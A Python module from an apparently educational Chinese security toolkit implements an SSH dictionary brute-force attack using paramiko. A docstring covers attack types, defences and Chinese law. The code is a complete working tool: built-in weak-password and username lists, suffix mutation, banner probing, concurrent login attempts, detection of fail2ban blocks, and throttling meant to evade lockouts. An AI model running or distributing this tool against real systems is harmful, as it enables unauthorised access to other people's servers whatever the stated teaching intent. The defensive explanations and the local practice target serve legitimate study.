"""
功能 11：SSH 暴力破解 —— 算法层（纯算法，不碰 GUI）

==============================================================================
什么是暴力破解？为什么它能成功？
==============================================================================

暴力破解（brute force）不破解任何加密算法。它做的事极其朴素：
**把可能的密码一个个拿去试，直到试中为止。**

它能成功，靠的不是技术，而是人性 —— 大量用户的密码是：

    123456 / password / admin123 / qwerty / 111111

这些密码早年被拖库泄露过无数次，被整理成"字典"公开流传。
攻击者拿这份字典去试，命中率高得离谱。所以严格的说：

    **暴破不是"猜"密码，是"查表"——查人类最常犯的错。**

==============================================================================
三种打法的区别（这是面试和理解的重点）
==============================================================================

1. 字典攻击（Dictionary Attack）  ← 本功能用的
   拿一份预先准备好的密码清单去试。
   字典来源：历史泄露库（rockyou.txt 有 1400 万条）、常见弱密码榜、
   目标相关信息（公司名、生日、手机号）。
   效率：极高。前 1000 个密码能覆盖相当比例的账号。

2. 暴力枚举（Brute Force / Exhaustive）
   穷举所有字符组合：a, b, ..., aa, ab, ...
   8 位小写字母 = 26^8 ≈ 2088 亿种，按每秒 5 次算要约 1300 年。
   现实中只对"已知是 4 位数字"这类极小空间有用。

3. 撞库（Credential Stuffing）
   不是猜，是拿 A 站泄露的"账号+密码"去试 B 站。
   利用的是人复用密码的习惯。这是目前成功率最高的攻击方式，
   防御手段只有 MFA（多因素认证）。

本功能实现字典攻击 + 可选的"规则变形"（给字典里的词加后缀）。

==============================================================================
本模块要处理的四个真实问题
==============================================================================

【问题一】怎么判断"密码错了"和"被封了"？
    paramiko 对不同情况抛不同的异常，必须分开处理：

        AuthenticationException  → 密码确实错了（服务器明确说 FAILURE）
        socket.timeout / OSError → 网络不通 / 端口没开 / 超时
        SSHException / EOFError  → 握手阶段就断了 —— 极可能是被封禁

    第三类和第二类现象很像，但含义完全不同：
    "连不上"可能是你 IP 写错了；"握手即断"说明 **你已经被 fail2ban 封了**，
    再试下去毫无意义，还会坐实攻击行为。所以必须能识别出来并停下。

【问题二】为什么必须做频率控制（delay）？
    两个原因，一个是技术的一个是道德的：
      - 技术：不加延迟，几秒内几百次失败 → 触发封禁 → 后面全是无用功。
        慢反而更快拿到结果。
      - 道德/法律：无节制的暴破本身就是对目标服务的DoS，属于破坏行为。
    真实渗透测试中，暴破阶段往往要跑几个小时甚至几天，就是因为要控频率。

【问题三】同一个账号不能并发太多
    如果 8 个线程同时用同一个用户名试 8 个密码，服务器会认为
    "这个账号在被攻击"，可能触发账号锁定，把**正常用户**也锁在门外。
    真实工具（hydra 等）的做法是：对每个用户名串行/低并发地试密码。
    本模块采用：外层遍历用户名（串行），内层对密码并发。

【问题四】密钥认证的干扰
    paramiko 默认会尝试本地的 SSH 密钥和 ssh-agent。
    如果不关掉，你测的是"密码认证"，它可能先拿密钥认证成功了，
    结果就完全不对。必须 allow_agent=False, look_for_keys=False。

==============================================================================
防御视角（学攻击是为了会防守）
==============================================================================

针对 SSH 暴破，有效的四道防线，按有效性排序：

  1. 禁用密码登录，改用密钥（PasswordAuthentication no）
     —— 一击致命。没有密码可猜，暴破直接失效。
  2. 多因素认证（MFA）
     —— 就算密码泄露也进不去，同时防住撞库。
  3. fail2ban / 频率限制
     —— 失败几次就封 IP，把暴破成本抬高到不可行。
  4. 强密码 + 改端口 + 只允许特定 IP
     —— 改端口只能挡掉无差别扫描，对针对性攻击无效，别迷信。

==============================================================================
法律红线
==============================================================================
《刑法》第 285 条：非法侵入计算机信息系统罪，三年以下有期徒刑或拘役。
《网络安全法》第 27 条：禁止非法侵入他人网络。

本模块只对**你自己拥有或有书面授权**的机器使用。
默认目标是自带的本地靶场（127.0.0.1），请用那个练手。
"""

import itertools
import socket
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import paramiko

DEFAULT_PORT = 22
DEFAULT_TIMEOUT = 6.0

# ---------------------------------------------------------------------------
# 内置弱密码字典
# 这些是真实泄露库中最高频的密码，也是安全自查的标准检查项。
# 用途：测试自己的账号是否在用弱密码（防守），或在自有靶场上演示（教学）。
# ---------------------------------------------------------------------------
BUILTIN_PASSWORDS = [
    # 纯数字
    "123456", "1234567", "12345678", "123456789", "1234567890",
    "123123", "123321", "12345", "1234", "111111", "11111111",
    "000000", "888888", "666666", "654321", "112233", "121212",
    "100200", "123654", "1314520", "5201314", "520520",
    "147258369", "159753", "987654321", "12344321", "123123123",
    # 键盘序列
    "qwerty", "qwertyuiop", "qwerty123", "1q2w3e4r", "1q2w3e",
    "1qaz2wsx", "qwe123", "qweasd", "asdf1234", "zxcvbn",
    "qazwsx", "asdfgh", "1234qwer", "123qwe", "abcd1234",
    # 常见英文词
    "password", "password1", "password123", "passwd", "pass", "pass123",
    "admin", "admin123", "administrator", "root", "toor", "test", "test123",
    "letmein", "welcome", "iloveyou", "monkey", "dragon", "sunshine",
    "princess", "football", "baseball", "master", "shadow", "superman",
    "trustno1", "michael", "jennifer", "jordan", "harley", "ranger",
    "hunter", "buster", "thomas", "summer", "tigger", "login", "default",
    "changeme", "secret", "abc123", "abcd1234", "a123456", "123456a",
    "1qaz!QAZ", "P@ssw0rd", "Passw0rd", "passw0rd", "p@ssw0rd", "Pass@123",
    # 服务/系统默认
    "git", "gitlab", "oracle", "mysql", "postgres", "redis", "mongodb",
    "tomcat", "jenkins", "ubuntu", "debian", "centos", "raspberry",
    "pi", "raspberrypi", "vagrant", "docker", "ansible", "nginx", "apache",
    # 中文环境常见
    "woaini", "woaini1314", "a5201314", "wang", "zhang", "li", "chen",
    "123456abc", "abc123456", "a123456789", "woaini123", "520", "123456789a",
]

# 常见用户名
BUILTIN_USERS = [
    "root", "admin", "administrator", "test", "testuser", "user", "guest",
    "git", "oracle", "mysql", "postgres", "ubuntu", "centos", "pi",
    "deploy", "jenkins", "nginx", "ftp", "backup", "operator", "manager",
]

# 状态常量
ST_SUCCESS = "success"    # 登录成功
ST_FAILED = "failed"      # 密码错误
ST_BLOCKED = "blocked"    # 疑似被封禁（握手即断）
ST_ERROR = "error"        # 网络错误 / 超时 / 协议不支持


def load_wordlist(path, limit=None):
    """
    从文件加载字典，一行一个密码。
    自动跳过空行和 # 开头的注释行，并尝试多种编码（字典文件常见 GBK）。
    """
    out = []
    for enc in ("utf-8", "gbk", "latin-1"):
        try:
            with open(path, "r", encoding=enc, errors="strict") as f:
                for line in f:
                    line = line.rstrip("\r\n").strip()
                    if not line or line.startswith("#"):
                        continue
                    out.append(line)
                    if limit and len(out) >= limit:
                        break
            return out
        except UnicodeDecodeError:
            out = []
            continue
    raise ValueError(f"无法用常见编码读取字典文件：{path}")


def expand_with_suffixes(words, suffixes=None):
    """
    规则变形：给字典里的每个词加上常见后缀。

    这是真实攻击中提高命中率的常用手法 —— 人不会直接设 "password"，
    但会设 "password123" "password!"。所以字典+变形比纯字典有效得多。

    注意这会让字典体积成倍增长，暴破时间同比变长。
    """
    suffixes = suffixes or ["123", "1", "!", "2024", "2025", "123456", "@123"]
    out = list(words)
    for w in words:
        for s in suffixes:
            out.append(w + s)
    # 去重但保持顺序
    seen = set()
    uniq = []
    for w in out:
        if w not in seen:
            seen.add(w)
            uniq.append(w)
    return uniq


class Throttle:
    """
    全局节流器：保证任意两次请求之间至少间隔 interval 秒。

    为什么不在每个线程里 sleep？
        8 个线程各 sleep 0.5 秒，整体速率是 8/0.5 = 16 次/秒，节流失效。
        必须是**全局**的时间戳控制，才能让速率真的是 1/interval 次/秒。
    """

    def __init__(self, interval):
        self.interval = max(0.0, interval)
        self._lock = threading.Lock()
        self._next_at = 0.0

    def wait(self):
        if self.interval <= 0:
            return 0.0
        with self._lock:
            now = time.time()
            at = max(now, self._next_at)
            self._next_at = at + self.interval
        wait = at - time.time()
        if wait > 0:
            time.sleep(wait)
        return wait


def probe(host, port=DEFAULT_PORT, timeout=4.0):
    """
    探一下端口开不开、对方是什么 SSH 版本。

    这是暴破前的第一步 —— 端口都不开就别费劲了。
    顺带拿 SSH banner（形如 "SSH-2.0-OpenSSH_8.9p1 Ubuntu"），
    它能告诉你对方的系统和版本，属于信息收集。
    """
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        banner = s.recv(256).decode("utf-8", "ignore").strip()
        s.close()
        return {"ok": True, "open": True, "banner": banner}
    except socket.timeout:
        return {"ok": False, "open": False, "msg": "连接超时（端口可能被防火墙丢弃）"}
    except ConnectionRefusedError:
        return {"ok": False, "open": False, "msg": "连接被拒绝（端口未开放）"}
    except OSError as e:
        return {"ok": False, "open": False, "msg": f"网络错误：{e}"}


def try_login(host, port=DEFAULT_PORT, username="", password="",
              timeout=DEFAULT_TIMEOUT):
    """
    用一组账号密码试一次登录。

    返回结果字典，status 字段是四选一：
        ST_SUCCESS  登录成功
        ST_FAILED   密码错误
        ST_BLOCKED  疑似被封禁（握手阶段就断，fail2ban 的典型表现）
        ST_ERROR    网络问题 / 超时 / 服务端不支持密码认证
    """
    t0 = time.time()
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            host, port=port, username=username, password=password,
            timeout=timeout, banner_timeout=timeout, auth_timeout=timeout,
            # 关键：关掉密钥和 agent，否则测的就不是密码认证了
            allow_agent=False, look_for_keys=False,
        )
        return {
            "status": ST_SUCCESS, "ok": True,
            "username": username, "password": password,
            "msg": "登录成功", "elapsed": time.time() - t0,
        }

    except paramiko.AuthenticationException:
        # 服务器明确回复了 FAILURE —— 密码不对，这是"有效"的失败
        return {
            "status": ST_FAILED, "ok": False,
            "username": username, "password": password,
            "msg": "密码错误", "elapsed": time.time() - t0,
        }

    except paramiko.BadAuthenticationType as e:
        # 服务端压根不接受密码认证（只允许密钥）—— 暴破无从谈起
        return {
            "status": ST_ERROR, "ok": False,
            "username": username, "password": password,
            "msg": f"服务端不接受密码认证（{e}）", "elapsed": time.time() - t0,
        }

    except (paramiko.SSHException, EOFError) as e:
        # 握手阶段就断了 —— 大概率是被封禁，也可能是协议不兼容
        msg = str(e)
        blocked_kw = ("banner", "dropped", "reset", "closed", "EOF")
        st = ST_BLOCKED if any(k in msg.lower() for k in blocked_kw) else ST_ERROR
        return {
            "status": st, "ok": False,
            "username": username, "password": password,
            "msg": f"{'连接被中断（疑似封禁）' if st == ST_BLOCKED else '协议错误'}：{msg}",
            "elapsed": time.time() - t0,
        }

    except socket.timeout:
        return {
            "status": ST_ERROR, "ok": False,
            "username": username, "password": password,
            "msg": "连接超时", "elapsed": time.time() - t0,
        }
    except OSError as e:
        return {
            "status": ST_ERROR, "ok": False,
            "username": username, "password": password,
            "msg": f"网络错误：{type(e).__name__}", "elapsed": time.time() - t0,
        }
    except Exception as e:
        return {
            "status": ST_ERROR, "ok": False,
            "username": username, "password": password,
            "msg": f"{type(e).__name__}: {e}", "elapsed": time.time() - t0,
        }
    finally:
        try:
            client.close()
        except Exception:
            pass


def brute(host, port=DEFAULT_PORT, usernames=None, passwords=None,
          workers=4, delay=0.0, timeout=DEFAULT_TIMEOUT,
          stop_on_success=True, block_threshold=4,
          progress_cb=None, result_cb=None, stop_event=None):
    """
    批量暴破主流程。

    并发模型（重要）：
        外层：**串行**遍历用户名
        内层：对当前用户名的密码列表**并发**尝试

        为什么不一起并发？见文件头【问题三】——同一账号高并发会触发账号锁定。

    参数：
        delay           每次请求之间的最小间隔（秒）。强烈建议真实目标设 0.5 以上。
        stop_on_success 某个账号试中后，是否跳过该账号剩余密码（默认 True）
        block_threshold 连续多少次"疑似封禁"就整体停下（防止傻试）
        progress_cb(done, total, msg)
        result_cb(info) 每次尝试都回调，UI 可以实时显示"正在试什么"
        stop_event      threading.Event，set() 后尽快停止

    返回：
        {
          "ok": 是否至少攻破一个,
          "found": [{"username":..., "password":...}],
          "requests": 总请求数,
          "elapsed": 耗时（秒）,
          "blocked": 是否因疑似封禁而中止,
          "stopped": 是否被用户中止,
        }
    """
    usernames = list(usernames or ["root"])
    passwords = list(passwords or BUILTIN_PASSWORDS)

    total = len(usernames) * len(passwords)
    found = []
    requests = 0
    done = 0
    blocked = False
    stopped = False
    consec_blocked = 0
    t0 = time.time()

    throttle = Throttle(delay)

    def stopped_now():
        return stop_event is not None and stop_event.is_set()

    # 分批提交而不是一次性全提交：
    # 密码字典动辄上千条，全提交的话一旦试中就要取消上千个已建连接，
    # 既浪费又慢（停止按钮会明显卡顿）。每批只放 workers×2 个，
    # 保证线程不空转，同时取消时最多损失一批。
    batch_size = max(workers, 1) * 2

    for user in usernames:
        if stopped_now() or blocked:
            break

        remaining = list(passwords)
        pos = 0
        hit = False

        while pos < len(remaining) and not hit and not blocked and not stopped_now():
            chunk = remaining[pos:pos + batch_size]
            pos += batch_size

            ex = ThreadPoolExecutor(max_workers=max(1, workers))
            futs = {}
            try:
                for pwd in chunk:
                    if stopped_now():
                        break
                    futs[ex.submit(_attempt, host, port, user, pwd,
                                   timeout, throttle)] = pwd

                for fut in as_completed(futs):
                    if stopped_now():
                        stopped = True
                        break

                    try:
                        r = fut.result()
                    except Exception as e:
                        r = {"status": ST_ERROR, "ok": False, "username": user,
                             "password": futs[fut], "msg": str(e), "elapsed": 0}

                    requests += 1
                    done += 1
                    if result_cb:
                        result_cb(r)
                    if progress_cb:
                        progress_cb(done, total, f"{user}:{r['password']} → {r['msg']}")

                    if r["status"] == ST_SUCCESS:
                        found.append({"username": user, "password": r["password"]})
                        consec_blocked = 0
                        if stop_on_success:
                            hit = True              # 这个账号拿下，跳剩余密码
                            _cancel_all(futs)
                            break
                    elif r["status"] == ST_BLOCKED:
                        consec_blocked += 1
                        if consec_blocked >= block_threshold:
                            blocked = True
                            _cancel_all(futs)
                            break
                    else:
                        consec_blocked = 0
            finally:
                ex.shutdown(wait=False, cancel_futures=True)

    return {
        "ok": len(found) > 0,
        "found": found,
        "requests": requests,
        "total": total,
        "elapsed": time.time() - t0,
        "blocked": blocked,
        "stopped": stopped,
        "tested_users": len(usernames),
        "tested_passwords": len(passwords),
    }


def _attempt(host, port, user, pwd, timeout, throttle):
    """worker：先过节流器，再发起登录"""
    throttle.wait()
    return try_login(host, port, user, pwd, timeout)


def _cancel_all(futs):
    for f in futs:
        f.cancel()


def estimate(accounts, passwords, delay=0.0, workers=4, per_request=0.25):
    """
    估算暴破耗时。

    两种情况取较大者：
      - 受节流限制：每个请求间隔 delay，总时长 = 次数 × delay
      - 受并发限制：workers 个并发，每个请求耗时 per_request
    """
    n = max(1, accounts) * max(1, passwords)
    per = max(delay, per_request / max(1, workers))
    seconds = n * per
    return {
        "requests": n,
        "seconds": seconds,
        "text": (f"{seconds:.0f} 秒" if seconds < 90
                 else f"{seconds/60:.1f} 分钟" if seconds < 5400
                 else f"{seconds/3600:.1f} 小时"),
    }


def generate_combinations(words, max_len=4, charset="0123456789"):
    """
    纯暴力枚举（教学演示用，展示组合爆炸）。
    默认只枚举纯数字 1~4 位 —— 已经是 11110 种了。
    """
    out = []
    for n in range(1, max_len + 1):
        for tup in itertools.product(charset, repeat=n):
            out.append("".join(tup))
    return out
